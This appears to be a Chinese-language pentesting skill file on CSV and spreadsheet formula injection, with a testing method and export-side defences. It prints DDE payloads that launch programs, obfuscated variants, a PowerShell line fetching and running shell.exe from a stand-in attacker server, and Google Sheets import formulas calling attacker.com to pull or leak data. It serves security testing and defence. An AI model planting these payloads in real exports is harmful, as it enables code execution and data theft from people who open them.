---
name: csv-formula-injection
description: >-
  CSV 公式注入——导出、导入或用户字段进入表格/报表工具时用。
category: web
layer: technique
tags: [technique, web, csv, formula, injection]
---

# 技能：CSV 公式注入

> **加载判据**：本技能涵盖 CSV 与电子表格场景中的公式/DDE 式注入、混淆、云表格原语以及安全的测试方法。
## 0. 快速上手

当单元格在 Excel、LibreOffice Calc 或类似软件中打开时，可能触发公式求值的字符（通常仅当该单元格被解释为公式时）：

```text
=
+
-
@
```

测试单元格可能长这样：

```csv
name,value
test,=1+1
test,+1+1
test,-1+1
test,@SUM(1+1)
```

**路由提示**：测试 CSV 导出、后台报表或在电子表格中打开的用户数据时，优先关注这些前缀字符。
## 1. DDE 注入（Excel / LibreOffice）

动态数据交换（DDE）和外部调用模式在电子表格中曾被滥用。以下示例用于**受控实验**复现：

```text
DDE("cmd";"/C calc";"!A0")A0
```

```text
@SUM(1+1)*cmd|' /C calc'!A0
```

```text
=2+5+cmd|' /C calc'!A0
```

```text
=cmd|' /C calc'!'A1'
```

PowerShell 风格的链式调用（仅限实验；将主机和 payload 替换为无害的等价物）：

```text
=cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0
```## 2. 混淆

防御性解析器可能剥离明显的模式；测试者可以尝试噪声和空格（同样仅限允许的场景）：

```text
AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
```

`=` 后加额外空格：

```text
=         cmd|'/c calc.exe'!A
```

分散字符 / 异常空格（概念模式——按解析器调整）：

```text
=    C    m D    |'/c calc.exe'!A
```

`rundll32` 风格：

```text
=rundll32|'URL.dll,OpenURL calc.exe'!A
```## 3. Google Sheets

如果导出的数据随后在 **Google Sheets** 中打开，或表格从不可信 CSV 拉取数据，这些函数可能导致**出站请求**或**跨文档数据拉取**：

**数据外传 / 探测（将 URL 替换为你的授权回调地址）：**

```text
=IMPORTXML("http://attacker.com/", "//a/@href")
```

其他高风险导入：

```text
=IMPORTRANGE("spreadsheet_url", "range")
=IMPORTHTML("http://attacker.com/table", "table", 1)
=IMPORTFEED("http://attacker.com/feed.xml")
=IMPORTDATA("http://attacker.com/data.csv")
```

记录执行了哪个函数以及产生了哪些网络副作用。
## 4. 测试方法

1. **绘制汇聚点** —— 任何输出 **CSV、XLSX 或制表符分隔**内容的功能：管理员导出、审计日志、用户名单、账单报表、搜索结果。
2. **追踪用户可控字段** —— 个人资料字段、工单标题、交易备注、标签、ZIP 导出中的文件名——任何回显已存储输入的列。
3. **注入公式前缀** —— 先用无害算术（`=1+1`、`+1+1`）检测是否会求值；仅按规则升级。
4. **在目标软件中打开** —— 匹配受害者工作流：Excel 桌面版、LibreOffice、Google Sheets 导入、特定区域设置的小数分隔符。
5. **证据** —— 截图/记录单元格是显示计算结果、安全警告还是 DDE 提示；注明产品版本。

**注意**：关注 `user input -> export -> opened in spreadsheet software` 这条链。
## 5. 防御

应用与导出层的缓解措施：

- **以单引号为前缀** —— 在许多电子表格应用中，开头的 `'` 会强制按**文本**解释：`'=cmd|...` 会按字面显示。
- **以制表符为前缀** —— 某些管道在正确摄入时会把以制表符开头的字段视为非公式文本。
- **去除或中和开头的触发字符** —— 在导出时删除或转义开头的 `=`、`+`、`-`、`@`（以及 Unicode 形近字符）。
- **CSV 编码** —— 使用一致的引号；校验列类型；避免将原始公式字符串未经净化就传入财务/报表模板。
- **用户教育** —— 未经策略允许，不要启用外部数据 / DDE。

示例安全导出转换（概念性）：

```text
输入：  =1+1
输出： '=1+1   OR   \t=1+1   OR   （空前缀）并按 RFC 4180 对引号做转义
```

**注意**：在关联业务导出、报表和 API 导出参数时，结合注入、业务逻辑与 API 安全技能。
